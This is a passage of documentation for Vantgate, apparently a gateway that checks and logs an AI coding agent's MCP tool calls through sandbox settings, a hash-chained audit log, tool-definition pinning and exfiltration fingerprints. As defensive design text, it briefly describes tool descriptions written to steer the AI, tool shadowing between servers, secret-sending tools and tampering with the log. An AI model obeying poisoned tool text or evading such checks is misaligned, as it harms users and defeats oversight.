MCP servers and hooks, and so Vantgate itself, run outside that sandbox and keep working. What changes for the AI's shell (Claude Code 2.1.356 on Linux):

- Linux and WSL2 need `bubblewrap` and `socat` installed. With `failIfUnavailable`, Claude Code does not start without them.
- It reaches only the sites in `allowedDomains`, and Claude Code asks you about others. It writes only to the project, temporary folders and `allowWrite`; a folder listed there must exist. Add what your tools need.
- `git add -A` and `git add .` fail with `can only add regular files`, because the sandbox puts empty stand-ins such as `.bashrc` in the project. Put these names in `~/.config/git/ignore`, one per line: `/.bash_profile /.bashrc /.claude/ /.gitconfig /.gitmodules /.idea /.mcp.json /.profile /.ripgreprc /.vscode /.zprofile /.zshrc`. Files that are already in git are not affected; add a new one of these with `git add -f` in your own terminal.
- A server the AI starts in one command is not reachable from its next command.
- Run `vantgate setup --write`, `vantgate stop` and `vantgate pins --accept` in your own terminal.

## Files in the state folder

The folder belongs to one account of this computer, the one that the AI client runs as. A command run as root (`sudo vantgate stop`) writes nothing in a folder that another account holds, or in one below it, because a link put there would lead root to any file; it says whose folder it is. `sudo -u <name> vantgate stop` does it as that account. In a container, `docker exec -u <uid>`.

- `audit.jsonl`: the decision log. One line per decision with the tool name, allow or block, and the reason. Argument values are never logged. Each line contains the hash of the line before it. Every 20 MB it goes on in a new file (`audit.1.jsonl` is the oldest); nothing is deleted. Versions before 0.1.21 left some keys that stood in a server command or address in it (a header such as `X-Api-Key: ...`, a key in the path of a URL). If yours had one, get a new key: the log is not rewritten, and `export-log`, `bug-report` and the lists leave the old one out where they recognize it.
- `private-prints.txt` and `private-key.json`, only with a tool marked `private`: keyed fingerprints of what those tools returned, not the text, so another server's sending tool can recognize it. The key is encrypted by the system where it can be. Fingerprints older than the session are ignored, and an old file is deleted at the next start.
- `bin/vantgate` (Linux and macOS), when vantgate is in a folder that only your shell knows: a few lines of shell that your client configs start instead. It finds vantgate also for an app opened from the desktop and after you switch to another Node.js version, and starts nothing when vantgate is not there. `vantgate setup --write` puts it back when it is missing.
- `known-packages.txt`: names of public packages a registry has said are there and older than 30 days, used only when it does not answer; `used` before a name says that npm counted enough downloads of it, or that you allowed it
- `asked-packages.jsonl`: with the Claude Code plugin, the package names it asked you about and whether the command then ran, so that it does not ask twice in a session; such a line counts for one day. For the plugin and the proxy, a hash for each project whose install you allowed, which counts until something else would run. The file is emptied when it reaches 1 MB.
- `address-prints.txt`: keyed hashes of the e-mail addresses, links and bank accounts that stood in tool results, made with the same `private-key.json`, so a sending tool that sends to one is asked about. The addresses themselves are not kept. `address-trusted.txt` holds the same kind of hashes for addresses you allowed or, with the Claude Code plugin, typed in a request.
- `key-prints.txt`, only after a tool read a file where keys are kept: keyed hashes of its secret values, made with the same `private-key.json`, so a later call that carries one is recognized.
- `used-*.yaml`: a copy of the policy last used, to show what changed in it.
- `audit.jsonl.head`: the hash of the last line and the line count, so truncation is detected too. If the log does not end where this file says, the next write records that as `log-changed` and `verify-log` reports it from then on. To start a new log on purpose, move `audit.jsonl`, its numbered older files and `audit.jsonl.head` away together.
- `pins-*.json`: hashes of the approved tool definitions and of the server's name and version, and of tools held back because they changed or were added. `vantgate pins -- <server command>` lists the held-back tools; after reading a tool in the server, `vantgate pins --accept <tool> -- <server command>` approves exactly the definition that was held back. For a tool that changed, the list shows the description before and now and the parameter names that were added or removed; a change to anything else in the definition is named but not shown. A tool that is hidden because its definition looks like an attack is listed as `tool-text:<name>` with its definition (the first 10,000 characters). Such a text can steer the AI even when the tool is never called, so read all of it first; approve it by the name and number that stand under it (`--accept 'tool-text:<name>#<number>'`), which count for that text only; `--accept-all` leaves it out. The instructions a server gives your AI when it connects are approved the same way, under the name `server instructions`: when they change, the tools keep working and only the new text is held back until `vantgate pins --accept "server instructions" -- <server command>`. When a server reports another version than last time, that is logged and its tools are compared one by one: the ones that are the same keep working, and changed or new ones are held back. An app that does not ask for the list of tools again cannot call any until it does. A tool that was held back stays held in later sessions until you approve it, also when the server does not list its tools again. The AI is told that tools may be missing, so it can tell you. A server that reports another name, or another version while it is running, is refused as a whole: restart the client, and if it is still refused, accept it with `vantgate pins --accept "server version" -- <server command>`. The version is what the server says about itself: one that means harm need not change it, and a comparison of tool definitions cannot show that the code behind them changed.
- If another server in the same state folder already offers a tool with the same name, the audit log and `vantgate doctor` warn about it (tool shadowing: calls meant for one server may reach the other). The name alone is only a warning. A new tool whose description also repeats the other server's is held back until you approve it with `vantgate pins --accept`; the same package started twice, or in another version, is not.

To check that the log hasn't been altered:

```
vantgate verify-log
```

Two lines at once: versions 0.1.13 to 0.1.16 could, with several servers at work, write two lines at the same moment. `verify-log` then says `BROKEN` at the second one, from then on, and adds a note. Nobody has to have touched the log for that, but a line put in by hand looks the same, so read that line and the one before it: they should be calls you know, with nearly the same time. If they are, close your AI apps, move `audit.jsonl`, its numbered older files and `audit.jsonl.head` to another folder, and keep them; a new log starts with the next call. If they are not, or `verify-log` says `BROKEN` without the note, treat the log as changed.

This shows careless changes. A program that may write to the state folder could rebuild the whole log so that it fits again. To notice that, make a signed receipt now and then and keep it somewhere else:

```
vantgate verify-log --sign > receipt.json      # keep this off this computer
vantgate verify-log --against receipt.json     # was anything up to that moment changed?
```

The receipt holds the time, the number of lines, a hash and a signature, nothing from the log itself. The signing key (`log-key.json`) is encrypted by the system where it can be. What was written after the latest receipt is not covered.

The audit log is always on. When it cannot be written, because the disk is full for example, tool calls are refused until it can. To send it to a log system, `vantgate export-log` prints it as OpenTelemetry logs in the OTLP/JSON encoding, one record per line, which an OpenTelemetry Collector accepts at `/v1/logs`.

Vantgate won't start if the policy file or the state folder is inside the project folder (where Vantgate was started) or inside a folder named in the server command, because the server could then edit them and switch the checks off.
